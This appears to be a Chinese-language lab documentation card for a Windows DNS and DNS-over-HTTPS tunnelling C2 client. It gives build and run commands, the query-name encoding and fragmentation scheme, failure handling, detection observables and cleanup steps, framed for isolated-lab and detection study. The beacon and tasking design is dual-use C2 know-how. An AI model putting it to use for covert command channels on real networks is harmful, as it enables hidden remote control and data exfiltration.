构建：`cl /nologo /EHsc /std:c++17 /utf-8 DNSDoHTunnel.cpp dnsapi.lib winhttp.lib ws2_32.lib crypt32.lib bcrypt.lib`（MSVC 19.3x，VS 2022 17.x x64 开发者命令提示符；Windows SDK 10.0.22621；源码内也有 `#pragma comment(lib, "dnsapi.lib")` 等 5 条自动链接指令，输出 `DNSDoHTunnel.exe`，编译产物不提交；可用 `/DCSKF_TUNNEL_DOMAIN_DEFAULT=\"t.lab.test\"` 等形式改编译期默认值，正常用配置文件或参数注入）；MinGW-w64：`g++ -std=c++17 -O0 -Wall -Wextra -o DNSDoHTunnel.exe DNSDoHTunnel.cpp -lwinhttp -ldnsapi -lws2_32 -lcrypt32 -lbcrypt`。

校验：`g++ -std=c++17 -Wall -Wextra -fsyntax-only DNSDoHTunnel.cpp`（MinGW-w64 仅报 5 条 `#pragma comment` 的 `unknown pragmas` 警告）；`./DNSDoHTunnel.exe --selftest`（离线自检，预期 `SELFTEST OK (118 checks, 0 failed)`，退出 0，失败退出 3）。

静态检查与验证说明：本机 PATH 中没有 MSVC `cl`，**未用 `cl` 编译**。改用 MinGW-w64 `g++ 16.1.0`（MSYS2 UCRT64）做语法检查与链接：`g++ -std=c++17 -Wall -Wextra -fsyntax-only DNSDoHTunnel.cpp` 与 `g++ -std=c++17 -O0 -Wall -Wextra -o DNSDoHTunnel.exe DNSDoHTunnel.cpp -lwinhttp -ldnsapi -lws2_32 -lcrypt32 -lbcrypt` 均退出 0，除 5 条 `#pragma comment` 的 `-Wunknown-pragmas` 外无其它警告。链接后的程序只做不联网的自检与参数/配置分支：`--selftest` 输出 118 行 `SELFTEST PASS` 与 `SELFTEST OK (118 checks, 0 failed)`、退出 0（覆盖 Base32/Base64url 向量与拒绝项、QNAME 布局与长度/字符/序号越界、DNS 块分片→乱序/重复/缺片/冲突→重组、D03 三片 `result` 乱序重组、重复幂等、重复异内容与头部冲突 `E_FRAG`、120 秒超时、迟到片新缓冲、`b64` 分片与非法 `E_VERIFY`、`json` 分片 `E_FRAG`、信封 `E_JSON`/`E_VERSION`/`E_TYPE`/`E_ARG`/`E_FRAME`、RFC 8484 GET 向量与 wire 头字段、`?dns=` 构造、DNS 线缆响应解析（压缩指针、TXT 多字符串拼接、A 4 字节、NXDOMAIN、TC、ID 不符）、任务校验与 echo 骨架、DoH URL 校验）；`--help` 退出 0；`--bogus` 退出 1（`E_ARG`，`unknown option: --bogus`）；`--mode bad` 退出 1；`--mode doh --doh-url http://127.0.0.1:8443/dns-query --tls-ca ./ca.pem` 退出 1（`DOH_URL must start with https://`）；`--chunk-size 200` 退出 1（`field chunk_size out of range [1,128]`）；`--jitter 95` 退出 1；`--mode doh --tls-pin-sha256 nothex` 退出 1；`--mode dns --resolver-ip 999.1.1.1` 退出 1；`--mode dns --resolver-ip 127.0.0.1` 在本机（系统 DNS 列表不含 `127.0.0.1`）退出 1，提示 `system resolver list does not contain RESOLVER_IP 127.0.0.1 (configured DNS servers: […])`；配置里 `chunk_size` 写成字符串退出 3（`E_VERIFY`）；显式 `--config missing.json` 退出 1（`E_ARG`）。上述 `stderr` 输出已逐行用 `python3` 的 `json.loads` 校验为合法 JSON Lines。**未联网、未向任何解析器或 DoH 端点发送查询，未在隔离靶场对 R-C2X-61/96 服务端做端到端实测，也未实测 TLS 握手与证书校验分支**，证据状态为「文档核对」；临时源码与编译产物已删除，未入库。

隔离靶场运行示例（Bash；先把 `<...>` 换成本机靶场值；`--log-level DEBUG` 才会输出 `dns.query` 的完整 QNAME 与 `beacon.sleep`）：

- 传统 DNS（靶场网卡 DNS 已指向自建权威/测试解析器 `<RESOLVER_IP>`，`t.lab.test` 的子域委派到它）：`./DNSDoHTunnel.exe --mode dns --tunnel-domain t.lab.test --resolver-ip 127.0.0.1 --chunk-size 64 --max-beacons 2 --log-level DEBUG 2>dns.jsonl`。队列为空时预期日志依次出现 `config.loaded`（`mode=dns`）、每块一条 `dns.query`（`beacon chunk i/n qname=0-1.0-n.….t.lab.test ttl=…`）、`beacon.sent`、`beacon.sleep`，第二轮后 `dns.stop` 并退出 0。
- DoH（自建端点 `https://127.0.0.1:8443/dns-query`，证书由 `./certs/ca.crt` 签发且 SAN 含 `127.0.0.1`）：`./DNSDoHTunnel.exe --mode doh --doh-url https://127.0.0.1:8443/dns-query --tls-ca ./certs/ca.crt --max-beacons 2 --log-level DEBUG 2>doh.jsonl`；把 `--doh-method get` 加上可验证 `GET <path>?dns=<base64url>` 分支；已知叶证书指纹时加 `--tls-pin-sha256 <64 位小写十六进制>` 可同时验证指纹固定。测试 CA 与服务端证书的生成命令见 D04 第 9.5 节。
- 用 D04 的操作端接口入队一个 `echo` 任务后，下一轮应答应出现 `task.handled`、`result.sent`、`result.ok`（`task_state=completed`）；任务分多片时应在 `task.handled` 之前看到多轮查询对应的 TXT 应答；缺片 120 秒后出现 `reasm.timeout`。

## 预期行为与失败分支

正常链路（DoH 模式）：加载配置并核对 `doh_url`、加载 `<TLS_CA>`、`WinHttpOpen`、`WinHttpSetTimeouts`（`config.loaded`）→ 每轮按 `ts` 构造 `beacon` 信封，按 `<CHUNK_SIZE>` 切块，逐块 `POST <DOH_URL>`（或 `GET …?dns=`）→ 每次握手后先做证书自校验，再检查 `200` + `application/dns-message`，读取并解析 DNS 应答 → 有 TXT 则解码为信封、校验、重组（`DEBUG dns.query` 每块一条）→ `beacon.sent` → 本轮无任务则 `beacon.sleep`，有 `task` 则 `task.handled` 并用同样的 TXT 查询回传 `result`（`result.sent`）→ 回传应答里的 `ack` 记 `result.ok` → 按 `beacon_interval ×（1 ± jitter/100）` 休眠 → 下一轮。传统 DNS 模式仅把每次查询换成 `DnsQuery_A`，其余流程相同；`rc≠0` 的 `result` 仍以 `result` 回执，由服务端记 `failed`。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| 未知命令行参数、选项缺值 | 立即退出 | 1 | `E_ARG`（`fatal`） |
| `--mode` 非 `dns`/`doh`、`--doh-method` 非 `post`/`get`、`--max-beacons` 非非负整数 | 立即退出 | 1 | `E_ARG`（`fatal`） |
| 显式 `--config`/`CSKF_CONFIG` 路径不存在或不可读 | 立即退出 | 1 | `E_ARG`（`fatal`）；默认路径 `./cskf.json` 不存在则跳过文件层 |
| 配置文件超过 1 MiB、带 BOM、非 UTF-8、JSON 畸形、重复键、顶层非对象 | 立即退出 | 3 | `E_JSON`（`fatal`） |
| JSON 已知字段类型不符（如 `chunk_size` 写成字符串）、`CSKF_*` 数字环境变量不是十进制整数 | 立即退出 | 3 | `E_VERIFY`（`fatal`） |
| `tunnel_domain` 为空/超 253/含空标签/标签超 63/字符不在 `[a-z0-9-]`/标签首尾为 `-` | 立即退出 | 1 | `E_ARG`（`fatal`） |
| `resolver_ip` 不是 IPv4 字面量；`chunk_size` 不在 1–128；`tunnel_domain` 与 `chunk_size` 的最坏标签组合装不进 253 字符；`max_frame` 不在 1024–4194304；`beacon_interval` 不在 1–86400；`jitter` 不在 0–90；`log_level` 非枚举值；`tls_ca` 超 260 字符；`tls_pin_sha256` 非 64 位小写十六进制；`session_id` 非 16 位小写十六进制 | 立即退出 | 1 | `E_ARG`（`fatal`） |
| `doh_url` 不以 `https://` 开头、含空白/控制字符/`@`/`#`、IPv6 字面量、多冒号、端口越界、主机非法、长度不在 1–512 | 立即退出 | 1 | `E_ARG`（`fatal`） |
| DoH 模式 `tls_ca` 与 `tls_pin_sha256` 都为空 | 立即退出，不启动 | 1 | `E_ARG`（`fatal`） |
| `<TLS_CA>` 读不到/超过 1 MiB、无 PEM 证书块、PEM 内 Base64 非法、证书无法加入存储 | 启动时立即退出 | 3 | `E_VERIFY`（`fatal`：`TLS_CA unusable: …`） |
| `WinHttpOpen` 失败 | 立即退出 | 2 | `E_NET`（`fatal`） |
| 传统 DNS 模式：系统解析器列表不含 `<RESOLVER_IP>` | 立即退出，提示改靶场网卡 DNS 或改用 `--mode doh` | 1 | `E_ARG`（`fatal`，`remote_addr` 为 `<RESOLVER_IP>`） |
| 传统 DNS 模式：`DnsQueryConfig(DnsConfigDnsServerList)` 读取失败（拿不到系统 DNS 配置） | 记告警后继续（无法预检） | — | `WARN resolver.unverified` |
| 单块查询超时：DoH `12002 ERROR_WINHTTP_TIMEOUT`；传统 DNS `ERROR_TIMEOUT`、`DNS_ERROR_TRY_AGAIN_LATER` | 每次失败记 `dns.retry` 后按 500/1000 ms 退避，最多 3 次；3 次后本轮失败退出 | 2（3 次后） | `E_TIMEOUT`（`dns.retry`、`beacon.fail` 或 `result.fail`） |
| 单块查询网络类错误：DoH 12007/12029/12030 及其它 WinHTTP 错误（12015、12175 除外）；传统 DNS 其它 `DNS_STATUS` | 同上重试 3 次 | 2（3 次后） | `E_NET` |
| DoH 响应 HTTP 429、5xx；DoH/传统 DNS 的 SERVFAIL（RCODE=2，`DNS_ERROR_RCODE_SERVER_FAILURE`） | 按可重试错误重传 3 次 | 2（3 次后） | `E_RATE_LIMIT` / `E_INTERNAL`（`dns.retry`） |
| DoH 响应 DNS 应答意外置 TC 位 | 视为截断的异常应答，按可重试错误重传 3 次 | 3（3 次后） | `E_FRAME` |
| DoH TLS 失败：WinHTTP 栈返回 12175 `ERROR_WINHTTP_SECURE_FAILURE`，或握手后自校验失败（指纹不符、链/有效期/主机名不符） | 不重试，立即退出；自校验失败时不读取响应体、不解析 DNS 应答 | 3 | `E_VERIFY`（`beacon.fail`/`result.fail`；`fatal` 只用于启动期证书材料错误） |
| DoH HTTP 401；DNS `REFUSED`（RCODE=5，`DNS_ERROR_RCODE_REFUSED`） | 不重试，立即退出 | 4 | `E_AUTH`（若应答 TXT 带 `error` 信封则以信封短码为准） |
| DoH HTTP 403 | 不重试，立即退出 | 4 | `E_PERM` |
| DoH HTTP 404 | 不重试，立即退出 | 1 | `E_NOT_FOUND` |
| DoH HTTP 406/415；HTTP 200 但 `Content-Type` 缺失或不是 `application/dns-message` | 不重试，立即退出 | 3 | `E_TYPE` |
| DoH 其它非 200 状态码（未在上表列出的 3xx/4xx，例如 400） | 不重试 | 2 | `E_NET` |
| DoH `12015 ERROR_WINHTTP_LOGIN_FAILURE`（代理认证；本卡 `NO_PROXY`，回环直连不应出现） | 不重试 | 4 | `E_PERM` |
| DoH 响应体超过 65535 字节；DNS 报文短于 12 字节、ID 与查询（0）不符、QR=0、问题/记录截断、压缩指针越界或成环、TXT 字符串越过 RDATA、A 记录 RDATA 非 4 字节 | 不重试 | 3 | `E_FRAME` |
| DoH 或传统 DNS 应答 RCODE=NOTIMP（4） | 不重试 | 3 | `E_TYPE` |
| 应答 RCODE=FORMERR 或其它未列出的 RCODE | 不重试 | 3 | `E_FRAME` |
| 无任务：NXDOMAIN（DoH RCODE=3；传统 DNS `DNS_ERROR_RCODE_NAME_ERROR`）、传统 DNS `DNS_INFO_NO_RECORDS`、应答无 TXT 且无 A 记录、TXT 应答为空 | 视为本轮无任务，不记错误，等待下一轮 | — | 无错误日志（DoH 解出零长度 TXT 字符串时记 `DEBUG poll.empty`） |
| 应答 TXT 既不是以 `{` 开头的 JSON，也无法按 Base32 或带填充标准 Base64 解出以 `{` 开头的内容 | 记告警丢弃该条，继续处理本轮其它记录 | — | `E_VERIFY`（`txt.invalid`，WARN） |
| 应答 TXT 信封非法：JSON 畸形/BOM/重复键/尾随数据、`v`≠1、未知 `type`、`sid`/`tid`/`seq`/`total`/`enc`/`ts`/`rc`/`err` 非法或组合不符 | 记告警丢弃该条，继续 | — | `E_JSON`/`E_VERSION`/`E_TYPE`/`E_ARG`/`E_FRAG`（`envelope.invalid`，WARN） |
| 信封超过 `<MAX_FRAME>` | 记告警丢弃 | — | `E_FRAME`（`envelope.invalid`） |
| 信封 `sid` 与本会话的 `<SESSION_ID>` 不符 | 记告警丢弃 | — | `E_AUTH`（`envelope.foreign_sid`，WARN） |
| 查询名标签超 63、FQDN 超 253、线缆名超 255、数据标签含 `a–z2–7` 之外字符、`seq`≥`total`、`total`>1024、`idx`≥`count`、`count`>1024、块为空或超 128 字节（构造侧或解析/自检侧） | 配置期能发现的（`tunnel_domain` 与 `chunk_size` 组合）启动时退出 1；运行期构造失败按 `E_FRAME` 不重试；`parse_qname` 在自检/服务端侧直接拒绝 | 1 或 3 | `E_ARG` / `E_FRAME` |
| 分片缺失：`0..total-1` 未收齐 | 继续等待后续轮次的应答；从首片到达起 120 秒未齐由 `sweep()` 清理缓冲 | —（不退出） | `WARN reasm.timeout`（`E_TIMEOUT`，退出码分类为 2 但只记日志） |
| 分片乱序到达 | 按 `seq` 存入缓冲，收齐前不交付、不解析业务 `data` | — | 收齐后交付 |
| 重复 `seq` 且解码后载荷相同 | 幂等忽略，不覆盖 | — | `DEBUG reasm.dup` |
| 重复 `seq` 载荷不同；同 `(sid, tid)` 的 `type`/`enc`/`total` 与首片冲突；累计载荷超过 64 MiB | 丢弃该键缓冲，不交付 | — | `WARN reasm.error`（`E_FRAG`） |
| `b64` 分片 Base64 非法（字母表外字符、缺填充、填充位非 0） | 拒绝该片，不交付 | — | `WARN reasm.error`（`E_VERIFY`） |
| 多片 `utf8` 拼接后整体不是合法 UTF-8 | 丢弃缓冲 | — | `WARN reasm.error`（`E_VERIFY`） |
| 超时清理后迟到的分片 | 按新缓冲处理，不单独当作完整消息交付 | — | — |
| `task` 的 `data` 不是 JSON 对象，或 `command` 缺失/为空/超 128 字节、`args` 非字符串数组或超 32 项/单项超 512 字节、`timeout_s` 不在 1–3600 | 回 `error` 信封（`rc=1`、`E_ARG`），不执行 | — | `WARN task.invalid` |
| 同一 `tid` 的 `task` 重复到达 | 不重复执行，重发已缓存的 `result`（缓存最多 256 条） | — | `INFO task.duplicate` |
| 命令不是 `echo` | 不执行进程，回 `result`（`rc=1`、`E_ARG`，说明 `unsupported command in skeleton`） | — | `INFO task.handled`（`rc=1`） |
| 出站信封超过 `<MAX_FRAME>`，或按 `<CHUNK_SIZE>` 切块超过 1024 块 | 不发送 | 3 | `E_FRAME`（`beacon.fail`，或回传时的 `result.fail`） |
| 收到的 `error` 信封为 `E_AUTH`/`E_PERM` | 记录后立即退出 | 4 | `server.error`（ERROR 级） |
| 收到的 `error` 信封为 `E_RATE_LIMIT` | 记录，本轮结束后额外等待一个 `<BEACON_INTERVAL>` 再继续 | — | `WARN server.error` + `WARN poll.rate_limited` |
| 收到的 `error` 信封为其它短码 | 记录后继续 | — | `server.error`（`rc≥3` 为 ERROR，否则 WARN） |
| 收到本端不应处理的 `beacon`/`result` 类型（或注册响应等非预期 JSON 被当作信封） | 前者忽略；后者已在信封校验阶段按 `envelope.invalid` 丢弃 | — | `DEBUG envelope.unexpected` |
| `result` 回传后的应答又带来消息，处理深度超过 4 层 | 丢弃队列中剩余消息，继续主循环 | — | `WARN downlink.depth`（`E_FRAME`） |
| 控制台 Ctrl+C / Ctrl+Break | 停止标志在 ≤100 ms 分片内生效，结束当前等待并退出 | 0 | `INFO dns.stop` |
| 达到 `--max-beacons N` | 完成第 N 轮 beacon 及其应答处理后退出 | 0 | `INFO dns.stop` |

保留的差异与边界（按 D03 第 8.3 节写明，不自行新增字段）：

- 任务处理是骨架：只有 `echo` 有实际输出，其他命令返回 `result`（`rc=1`、`E_ARG`）由服务端记为 `failed`；不执行任何系统命令，不创建进程。
- **未实现 register 流程**：本卡直接使用配置的 `<SESSION_ID>` 发 `beacon`，不发送 D04 第 3 节的独立注册 JSON，也不解析注册响应 JSON（`v/sid/interval/jitter/max_frame/server_ts/lease_seconds`）。若服务端按 D04 §10.1 在首轮应答 TXT 返回注册响应 JSON（顶层无 `type` 字段），本卡会在 `parse_envelope()` 处按 `envelope.invalid`（`E_TYPE` 或 `E_ARG`）丢弃并继续，不会采用服务端下发的 `sid`/`interval`/`jitter`/`max_frame`；注册与租约对接由服务端对接卡或后续注册流程卡补齐，补齐点是在首轮 beacon 前增加一次独立 JSON 的 TXT 往返并以其 `sid` 替换 `<SESSION_ID>`。
- 本卡出站信封均为单分片（`beacon`/`result`/`error`：`seq=0`、`total=1`），查询名的 `<seq>-<total>` 标签恒为 `0-1`；不做 `result` 多分片与降片，超过 `<MAX_FRAME>` 或切块超过 1024 块直接退出 3；接收侧 `Reassembler` 已支持 `task`/`ack`/`error`（以及 D03 §5.3 的 `result` 示例）的多分片与 `utf8`/`b64` 重组，多分片结果发送与标签级 `seq`/`total` 分片留给后续卡。
- 标签布局 `<seq>-<total>.<idx>-<count>.<data-label>…<TUNNEL_DOMAIN>` 是本卡为完成闭环而锁定的写法：D03 §4.3 只规定 Base32 编码、去填充、标签 ≤63、FQDN ≤253 与按 `seq`/`total` 分片，D04 §10.1 把具体标签布局与 TTL 留给 R-C2X-61/96 写卡时锁定；若 61/96 采用不同布局，只需同步修订 `build_qname()`/`parse_qname()` 及相关自检，D03 层的 `parse_envelope()`/`Reassembler` 不受影响。
- A 记录只作短确认（4 字节 `IpAddress` 按大端拼成首个 32 位值记 `DEBUG dns.a_ack`），不承载任务或结果；本卡也不主动发 A 查询——A 字节只来自 TXT 查询应答里顺带出现的 A 记录（传统 DNS 遍历 `DnsQuery_A` 返回的整条记录链表，含应答与附加区；DoH 只解析应答区 answer）。
- 上行查询固定 QTYPE=TXT(16)、QCLASS=IN(1)，不发送 EDNS0（`ARCOUNT=0`、无 OPT），不做 DNSSEC，不使用 DNS over TLS/QUIC；应答 TXT 允许直接是紧凑 JSON、Base32 或兼容的标准 Base64（带填充），Base32 按 D03 §4.3 省略填充、解码时大小写不敏感。
- TTL 由服务端/权威侧决定：客户端只做 `DNS_QUERY_BYPASS_CACHE` 并对应答最小 TTL >5 秒记 `WARN dns.ttl`，不丢弃该应答，也不在客户端缓存应答；DNS 重传导致的重复 `seq` 靠 D03 幂等规则处理，信封 `ts` 只作信息字段，不用于去重；不得用 DNS 报文 ID 代替 `tid`（本卡 DoH 查询 ID 固定 0，传统 DNS 的 ID 由系统解析器生成，程序不读取）。
- DoH 每次查询新建 `WinHttpConnect`/`WinHttpOpenRequest`，读完响应即关闭，保持短连接、不复用连接池、不使用 HTTP 代理（`WINHTTP_ACCESS_TYPE_NO_PROXY`）；HTTP 版本由 WinHTTP 栈与服务器协商，程序不强制 HTTP/2，也不读取除状态码与 `Content-Type` 之外的响应头；不使用重定向（未显式设置重定向策略，由 WinHTTP 默认策略处理；重定向后的最终响应仍按上表的状态码与 `Content-Type` 校验，校验不通过即退出，不做专门的重定向管理）。
- `<DOH_URL>` 限定 `https://host[:port]/path[?query]`，不支持 IPv6 字面量、userinfo、片段与明文 `http://`；`--doh-method get` 仅把路径换成 `<path>?dns=<base64url>`，其它校验（Host、SNI、证书）相同。
- TLS 校验由“WinHTTP 栈常规校验（仅忽略未知 CA）+ 握手后自有校验”组成：自有校验以 `<TLS_CA>` 为独占信任锚离线重建链（`CERT_CHAIN_CACHE_ONLY_URL_RETRIEVAL`，不联网取 AIA/CRL、不做在线吊销检查）并用 `CERT_CHAIN_POLICY_SSL` 校验服务器用途、有效期与主机名，同时可选恒定时间比较叶证书 SHA-256；`<TLS_CA>` 文件可含多张 PEM 证书（如根与中间证书）；若只用 `<TLS_PIN_SHA256>` 而不提供 `<TLS_CA>`，则由指纹固定充当信任锚（WinHTTP 栈忽略未知 CA，仍检查主机名与有效期）；不支持 `<INSECURE>`。
- `<RESOLVER_IP>` 不能直接传给 `DnsQuery_A`（`pExtra` 必须为 `NULL`），传统 DNS 模式只能核对系统解析器列表是否包含它；靶场需在测试网卡上把 DNS 指向本地解析器，或改用 DoH 模式。
- `--mode`、`--doh-method`、`--max-beacons`、`--selftest`、`--help` 是本卡自定义选项，不是 D02 占位符；`--max-beacons` 不是 JSON 字段；本卡日志固定写 `stderr`，不读 `log_file`；`<TUNNEL_DOMAIN>`、`<RESOLVER_IP>`、`<CHUNK_SIZE>`、`<DOH_URL>` 为新增占位符，登记见上节。
- 离线自检中出现的 `www.example.com` 只用于复现 RFC 8484 §4.1 的查询编码向量（RFC 2606 保留文档域名），程序不会向它发查询；其余示例值（`t.lab.test`、`127.0.0.1`、`doh.lab.test`、`sid`/`tid`/时间戳）均为虚构或保留测试值。

## 对应检测观测

以下为写卡时按官方文档与库内检测资料整理的观测点；本卡未在真实网络或 EDR 下采集，具体事件字段与命中条件需在隔离靶场按 D15/D16 核对后回填。

- 解析器/权威日志（DNS 模式最直接的观测面）：日志中出现固定后缀 `<TUNNEL_DOMAIN>` 下的高频 TXT 查询；查询名首标签形如 `0-1`、次标签形如 `<idx>-<count>`，其后是 1–4 个长度 63 的整块标签加一个尾块，字符集为小写 base32 `a–z2–7`；QNAME 总长接近 253 字符上限、单标签接近 63；每轮块数 = ceil(信封字节 ÷ `<CHUNK_SIZE>`)（默认 64 字节时 `beacon` 约 2–3 块、`result` 块数随输出增长）；轮询周期为 `interval ± jitter`（默认 60 s ± 20%，即 48–72 s）；qtype 分布几乎只有 TXT（16），与 [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md) §2.1 所列 dnscat2 类隧道“qtype 在 TXT/MX/CNAME/A/AAAA 间交替”不同，本卡不轮换 qtype、不使用 A 查询，判据应按“固定 TXT + `数字-数字` 前缀 + 小写 base32 长标签”核对并按靶场环境治理误报。
- 查询名结构与熵：单标签长度接近 63、整体域名接近 253；与正常业务域相比标签长度分布集中且偏长、字符集受限（`a–z2–7` 与 `-`），N-gram/香农熵偏高；由于使用了 Base32（每 5 字节 → 8 字符）而非 hex，标签可见 `2–7` 与字母混排；同一客户端在同一秒内对同一后缀连发多个查询（同一信封的多块），下一轮在 `interval ± jitter` 后重复。
- 应答与 TXT/EDNS 异常：应答 TXT 内容为以 `{` 开头的紧凑 JSON 或高熵 base32 串；一条 TXT RDATA 含多个 `<character-string>` 且拼接后超过 255 字节；零长度 TXT（无任务，DoH 侧记 `DEBUG poll.empty`）；TXT 查询应答里夹带 A 记录（短确认，4 字节按大端解释）；NXDOMAIN 比例随无任务轮次升高（无任务时返回 NXDOMAIN 属 D04 约定，不等于解析失败）；权威侧 TTL 期望 0 或 ≤5 秒（TTL 偏大时本卡记 `WARN dns.ttl`，而 dnscat2 类隧道常固定 60，可作区分点）；本卡不发送 EDNS0/OPT，来自本客户端的查询无 OPT 记录；不含 EDNS0 时 UDP 应答超过 512 字节会被置 TC 并由系统解析器回退 TCP 53，解析器日志/抓包中可见 `TC=1` 的 UDP 应答后紧跟同一 QNAME 的 TCP 查询，或大 TXT 应答被截断——这属于协议正常回退，但“长 TXT 应答 + TCP 53 回退 + NXDOMAIN 交替”的组合本身是隧道特征。重传表现为同一 QNAME 在约 0.5 s、1.5 s 后重复；解析器拒绝时返回 REFUSED（本卡按 `E_AUTH` 退出 4）。
- DoH 侧连接与 SNI：正常靶场只会出现到 `<DOH_URL>`（默认回环 `127.0.0.1:8443`）的 HTTPS 请求，`POST` 带 `Content-Type` / `Accept: application/dns-message`，请求体是未编码的 wire-format DNS 报文（12 字节头：ID=0、FLAGS=`0x0100`、QDCOUNT=1、AN/NS/AR=0），或 `--doh-method get` 时 `GET <path>?dns=<base64url 无填充>`；每次查询一条短连接、时间上与本轮块数一致；HTTP 日志可见 `User-Agent: CSKF-Lab-DoHTunnel/1.0`（仅在 TLS 被中间终止或明文实验时可见，不应作为唯一判据）。TLS 侧：SNI 为 `<DOH_URL>` 主机名（用域名时）、证书链来自靶场自建 CA（不是公共受信 CA）、ALPN 与 JA3/JA4 由 Schannel 与系统版本决定，本卡不设置 TLS 扩展与密码套件，不能据此固定指纹。**到公共解析器的 DoH 连接**是需求行列出的检测点：本卡授权范围只包括自建端点或明确授权的测试解析器，若主机侧的 DoH 流量监控（防火墙/代理/Zeek 的 `ssl`+`http` 日志）发现该进程向公共 DoH 解析器（HTTPS 443 上的 `application/dns-message` 请求）发起连接，属于偏离授权与异常行为，应按出站策略与库内规则处置；字段判据见 [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md) §2.2、§2.3 与 §3.3。
- 主机侧：Sysmon 事件 ID 22（DNS Query，Sysmon v10 起提供，是否采集取决于所用配置）记录 `QueryName`、`QueryResults`、`Image`、`ProcessId`，可直接看到 `*.t.lab.test` 的长查询名与 TXT/NXDOMAIN 结果；事件 ID 3（Network Connect，默认禁用，按目标端口选择性开启）记录到 `<RESOLVER_IP>:53`（UDP/TCP）或 `<DOH_URL>` 主机端口的连接，DoH 模式下表现为同一进程反复对 443/8443 的短连接；事件 ID 7（Image Load）可见 `dnsapi.dll`、`winhttp.dll` 的加载；本卡不写盘，事件 ID 11（FileCreate）仅在放置配置、`<TLS_CA>` 或重定向日志时出现。字段说明见 [Sysmon 事件（Microsoft Learn）](https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events)。
- 服务端/权威侧（按 D04 日志与审计）：权威或 DoH 端点上按 `sid` 的查询节律、查询名布局与块序号、TXT 应答内容与 TTL、NXDOMAIN/空应答/REFUSED 记录、`beacon`→`task`→`result`→`ack` 流程及 `error` 信封；`error` 信封的 `E_AUTH`/`E_PERM`/`E_RATE_LIMIT` 会分别对应客户端退出 4 或加倍退避。
- ATT&CK 对照：T1071.004（Application Layer Protocol: DNS，命令与控制战术，`https://attack.mitre.org/techniques/T1071/004/`）与 T1071.001（Application Layer Protocol: Web Protocols，对应 DoH 承载，`https://attack.mitre.org/techniques/T1071/001/`）；两页本次写卡未重新抓取，URL 沿用库内已交付卡写法。库内可衔接资料：[C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)（§2.1 DNS 隧道、§2.2 HTTP(S)、§2.3 TLS 指纹、§3.3 Suricata）、[控制通道的审计、隔离、可停止性与检测关联](../../控制通道审计隔离与停止条件.md)（出站与回连路径、停用与清理）、[Sliver DNS C2 标签编码与分片](../sliver/DNS标签编码与分片.md)（同类 DNS 标签编码的对照）。

## 清理与回滚

- 停止程序：前台运行时按 Ctrl+C（停止标志在 ≤100 ms 分片内生效，写 `dns.stop` 后退出 0），或在隔离靶场用 `taskkill /IM DNSDoHTunnel.exe /F` 结束自建进程；用 `tasklist | findstr DNSDoHTunnel` 确认没有残留进程。
- 删除编译产物与临时文件：`DNSDoHTunnel.exe`、`DNSDoHTunnel.obj`、运行日志重定向文件（如 `dns.jsonl`、`doh.jsonl`）、为编译或测试临时创建的 `cskf.json` 与测试证书目录（`<TLS_CA>` 及其私钥 `<TLS_CA>.key`、`<TLS_CERT>`、`<TLS_KEY>`、`.csr`、`.srl`）；确认仓库与工作目录中没有这些文件。
- 清除配置残留：删除当前 shell 会话中的 `CSKF_*` 环境变量（Bash `unset CSKF_TUNNEL_DOMAIN CSKF_RESOLVER_IP CSKF_CHUNK_SIZE CSKF_DOH_URL CSKF_TLS_CA CSKF_TLS_PIN_SHA256 CSKF_CONFIG` 等，PowerShell `Remove-Item Env:CSKF_*`），检查重定向日志中只含虚构示例值或靶场值、不含证书内容与任务输出。
- 清理自建域测试记录：在自建权威/测试解析器上删除 `t.lab.test` 区域的动态记录、查询/应答日志与统计；撤销测试期间在隔离 DNS 上为 `<TUNNEL_DOMAIN>` 添加的 NS 委派与 A/AAAA 记录；等待递归解析器缓存按 TTL 过期（TTL 0 或 ≤5 秒时很快）或清空其缓存；不要对真实公网域名做测试，若曾错用须在对应 DNS 服务商处删除该测试记录并核对变更日志。
- 关闭测试解析器与 DoH 端点：停止自建权威/测试解析器与 DoH 服务，确认 `<RESOLVER_IP>` 的 53 端口（UDP/TCP）与 `<DOH_URL>` 的主机端口不再监听；把靶场测试网卡的 DNS 设置恢复为快照值；清空 DoH 端点与测试解析器的访问日志副本；若为测试把测试 CA 导入过系统信任库，从“受信任的根证书颁发机构”删除（本卡客户端只用 `<TLS_CA>` 文件校验，不需要导入系统信任库）。
- 清理观测残留：删除为排查而采集的抓包文件（`.pcapng`、`.etl`）、解析器日志副本、Suricata/Zeek 临时规则与防火墙为 53/443/8443 保留的测试放行项。
- 复验：对 `<DOH_URL>` 主机端口的测试连接（如 `Test-NetConnection <DOH_IP> -Port <DOH_PORT>`）应失败；`Resolve-DnsName` 查询 `t.lab.test` 应失败或不再返回测试记录；`Get-ChildItem` 检查工作目录只剩源码；在普通新会话中确认 `CSKF_*` 环境变量不存在、网卡 DNS 与快照一致。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符、配置注入、日志字段、退出码与短码。
- [协议与帧格式约定](../协议与帧格式约定.md)（R-C2X-D03）：§3 信封字段与 `enc`、§4.3 DNS 编码约束、§5 分片与重组（120 秒、1024 片、64 MiB、重复幂等）、§6 短码表、§8.3 代码卡对齐要求、§9 接口字段。
- [自研 HTTP(S) C2 服务端 API 契约](../server/API契约.md)（R-C2X-D04）：§9 TLS 与自签证书配置（§9.3 客户端校验与 `tls_pin_sha256`、§9.5 生成实验 CA）、§10.1 DNS 通道语义映射（记录类型、编码与分片、长度限制、TTL、空应答/NXDOMAIN/SERVFAIL、HTTP 语义映射表）。
- [控制通道与远程任务代码卡 README](../README.md)：目录导航与 R-C2X-12 的用途、依赖说明。
- [Sliver DNS C2 标签编码与分片](../sliver/DNS标签编码与分片.md)：同类 DNS 标签编码与分片对照、新增占位符登记写法参考。
- [WebSocket C2 收发（WinHTTP）](WebSocketC2.md)：同目录通道卡的卡头、日志、构建与收尾写法参考；其首帧 register 流程是本卡保留差异的对照。
- [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)、[控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)：检测观测衔接资料（均只作相对链接，未复制其内容）。
